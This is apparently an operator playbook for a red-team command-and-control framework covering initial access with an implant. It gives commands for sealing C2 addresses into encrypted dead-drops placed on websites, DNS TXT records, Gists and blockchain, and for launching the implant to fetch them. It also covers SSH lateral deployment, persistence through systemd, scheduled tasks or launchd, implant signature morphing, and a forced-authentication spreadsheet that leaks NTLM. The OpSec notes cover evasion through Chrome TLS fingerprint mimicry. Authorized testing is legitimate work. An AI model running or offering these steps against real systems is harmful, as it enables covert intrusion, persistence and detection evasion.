# Playbook 1 — Initial Access & Resilient Bootstrap

**Goal:** Get a first rascal into the target network, let it rediscover the mesh
**without any hardcoded infrastructure** (encrypted dead-drop cascade), deploy
from there scope-gated onto another in-scope host, set persistence, and morph
the implant signature when needed.

> ⚖️ Only within authorized scope. `deploy` enforces a `scope=<cidr>` gate;
> keep it tight.

> 🎯 **Upstream delivery vector:** this playbook starts *after* code execution.
> To manufacture the delivery artefact itself, the **Initial Access** card
> (`Tools ▾ → Initial Access`, see [Web-UI](../wiki/Web-UI.md)) builds an **ExcelCoon**
> forced-authentication `.xlsx` (T1187 — leaks NTLM / fires a beacon on victim
> open) plus the offline **RaccShells** / **RaccDrop** HTML builders. These are
> local, no-egress operator-side tools; capturing the leaked NTLM needs a
> separate listener (e.g. the `relay` capture command).

---

## Prerequisites

- Operator signing key (`sign <key>` or `sign -path <file>`; or `$APP_SYNC_KEY`).
- `$MESH_PSK` exported (the engagement's wire key) — binds discovery strings,
  dead-drops, and envelope crypto to this deployment.
- A built rascal (`kitgen generate …`, with the operator **public** key baked in).

## Step 1 — Seal the bootstrap blob (operator)

Instead of burning bootstrap multiaddrs into the binary, the operator seals the
current mesh entry points into a NaCl secretbox blob (key derived from `$MESH_PSK`):

```sh
# In the controller REPL:
deaddrop-encode 3600 /ip4/198.51.100.10/tcp/4001/p2p/12D3KooW...  /ip4/…/p2p/…
```

The output is a base64 blob **plus** a LoTS placement line. Without the PSK,
the blob reveals nothing (secretbox also provides authenticity). Publish it
over one or more channels:

| Channel | Placement | Agent flag |
|---|---|---|
| HTTPS | File on any site (uTLS fetch) | `--deaddrop-http https://…/x.txt` |
| DNS TXT | TXT record on a domain (DoH fetch) | `--deaddrop-doh-txt drop.example.com` |
| Gist/Snippet | raw Gist URL | `--deaddrop-gist https://…/raw` |
| LoTS | embedded into a trusted-site page | `--deaddrop-lots https://…` |
| Chain | OP_RETURN via explorer URL | `--deaddrop-chain https://…` |
| static | offline, into the binary/flag | `--deaddrop-static <blob>` |

## Step 2 — Start the rascal without `--bootstrap` (target)

The rascal resolves the peer addresses at runtime from the cascade and merges
them into its bootstrap list; `StartResilient` periodically re-resolves when the
peer count drops below the threshold (partition healing):

```sh
MESH_PSK='…' rascal \
  --psk "$MESH_PSK" \
  --deaddrop-http https://cdn.example.com/assets/sync.txt \
  --deaddrop-doh-txt drop.example.com \
  --engagement acme-2026
```

Without `--psk`, or with the wrong PSK, opening the blob fails — the drop gives
nothing away. The DHT rendezvous and protocol-extension strings are also derived
from the PSK (IOC-R1/R2), so there are no framework-typical constants on the wire.

## Step 3 — Deploy laterally (scope-gated, SSH)

From the foothold, seed another authorized host. `validate`/`deploy` take an SSH
password **or** a key path (`key:/path`) — prefer the key path, so no secret
ends up on argv:

```sh
use <foothold-peerID>
# first check read-only:
validate 10.10.5.20 svc-deploy key:/root/.ssh/deploy_key
# then deploy — scope= is mandatory (default-deny) and must contain the host:
deploy 10.10.5.20 svc-deploy key:/root/.ssh/deploy_key scope=10.10.5.0/24
```

The `scope=<cidr>` gate refuses to deploy outside the CIDR — deliberately keep
it tight.

## Step 4 — Persistence (check first, then set)

```sh
use <new-peerID>
persist probe        # read-only feasibility (which mechanism would work?)
persist install      # systemd / schtask / launchd, cred sanitizing
persist status
```

## Step 5 — Runtime morphing (optional)

Swap the implant signature in the field for a signed variant:

```sh
# Operator:
morph-sign ./rascal-variant2 <signing-key>
# Peer:
use <peerID>
morph ./rascal-variant2 <sig>       # verifies signature, re-execs in place
```

---

## OpSec Notes

- **Zero-infra in the binary:** no `--bootstrap` needed; the dead-drop cascade
  is swappable without rebuilding. Rotate blobs with a short TTL.
- **Channel diversity:** several `--deaddrop-*` at once → if one channel drops,
  the next kicks in (the cascade iterates with jitter).
- **uTLS on fetch:** the HTTPS/Gist/LoTS fetch runs over the Chrome uTLS
  RoundTripper (deterministic JA3/JA4, Chrome UA, session resumption).

## Rest-Gaps (honest)

- **TrashPandaPaws fallback — not integrated.** The planned Python beacon as a
  secondary C2 (rascal primary, Python as fallback) along with its ARM64 CI
  build and systemd unit template is **not** wired up. Currently only the
  TrashPandaPaws-inspired profile linter in `pkg/evasion/network.go` exists —
  no runnable fallback channel. So for "initial access via TrashPandaPaws"
  there is currently **no** supported flow; use the dead-drop cascade above.
- **Chain/Gist/LoTS providers** are functional, but their availability depends
  on the respective third-party service — test the specific channel before the
  engagement.

## Detection Pairing

- Re-bootstrap burst after peer loss: `detection/sigma/mesh_partition_heal.yml`
  (deliberately weak — the real detection is the correlation, see the rule).
- Persistence: the OS-native mechanisms (systemd/schtask/launchd) are visible
  through the standard Sysmon/auditd ProcessCreate/FileCreate events.

➡ Continue with [Playbook 2 — AD Attack via SOCKS5](ad-attack-socks5.md).
